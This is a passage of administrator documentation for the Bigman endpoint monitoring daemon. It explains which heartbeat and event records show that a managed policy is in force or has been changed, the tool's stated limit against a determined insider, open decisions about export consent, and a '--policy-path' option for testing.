| Policy in force | heartbeat `managed: true` and `policy_sha256` equal to the SHA-256 of the file you deployed | Your policy is applied. Alert on anything else |
| Policy not used | heartbeat `policy_error` | The file is there but refused; see the table above |
| Parts ignored | heartbeat `policy_unknown`, `policy_invalid` | The laptop's Bigman does not know a key, or a value is wrong |
| A test file in use | heartbeat `policy_path` | `bigmand` was started with `--policy-path` (below); it never reports `managed: true` |
| Checks off | heartbeat `checks` | Each automatic check and whether it is on |
| Something turned down | `settings_changed` with `lowered: true`; `by` says whether the user (Setup, tray, CLI) or the policy did it | A check, notification category or sink turned off, the file cleared, `min_severity` raised, evidence left out or heartbeats spaced further apart |
| The policy changed | `policy_changed`: `from` and `to` (the old and new SHA-256), `locked`, `lowered` (a setting locked before is not now), `policy_error` | The file appeared, changed, disappeared or became unusable. A change made while `bigmand` was stopped is recorded when it next starts |
| Bigman stopped | `stopped` with `reason` | A normal stop (`request`, `signal`) |
| Bigman went quiet | no heartbeat for two intervals | A kill, a crash, a laptop that is off, or a collector problem. Rules that match records cannot see this; it needs a check on the collector's side (the Wazuh pack ships one) |
| Restarted after a kill | `started` with `previous.clean: false` | It stopped without saying so |

`bigman export sample` prints one record of each kind, a policy_changed and a managed heartbeat included.

## The limit

**The daemon runs as the employee.** The employee can stop it, run a modified copy, or edit its store, and so change what it applies and what it reports. A policy therefore prevents accidental and casual changes and makes deliberate ones visible, through `settings_changed`, `policy_changed` and `stopped` records and heartbeats that stop or change. **It is not a control against a determined insider.** Anything that has to hold against the employee needs a root-owned component enforcing it, and Bigman does not have one for settings.

What a policy cannot do at all: nothing in it runs a command, changes the system, or hides anything from the employee.

## Open decisions

These are recorded as open owner decisions in the implementation plan (Part K) and are not settled by this release:

- **A policy can turn export on without the employee confirming it.** Bigman's product principle 5 says nothing leaves the machine unless the user configured it and saw what will be sent. When `[export]` in the policy turns a sink on, the employee is told in Setup what is sent and where, but does not confirm a preview first. Whether that is an accepted exception for a root-owned policy, or the employee must see the preview once, is undecided.
- **Nothing enforces settings against the employee.** See the limit above: a root-owned enforcer is not part of Bigman.

## Trying a policy without root

`bigmand --policy-path FILE` reads another file instead of `/etc/bigman/policy.toml`, and accepts one the employee's own account owns as well as root (every folder above it still must not be writable by group or others). It is enforced exactly the same way, which is what Bigman's own tests use. It cannot pass for your policy: every heartbeat and `started` record then carries `policy_path` with that file, and `managed` is always `false`, so a laptop running with it looks unmanaged in your SIEM. Setup says a test file is in use.
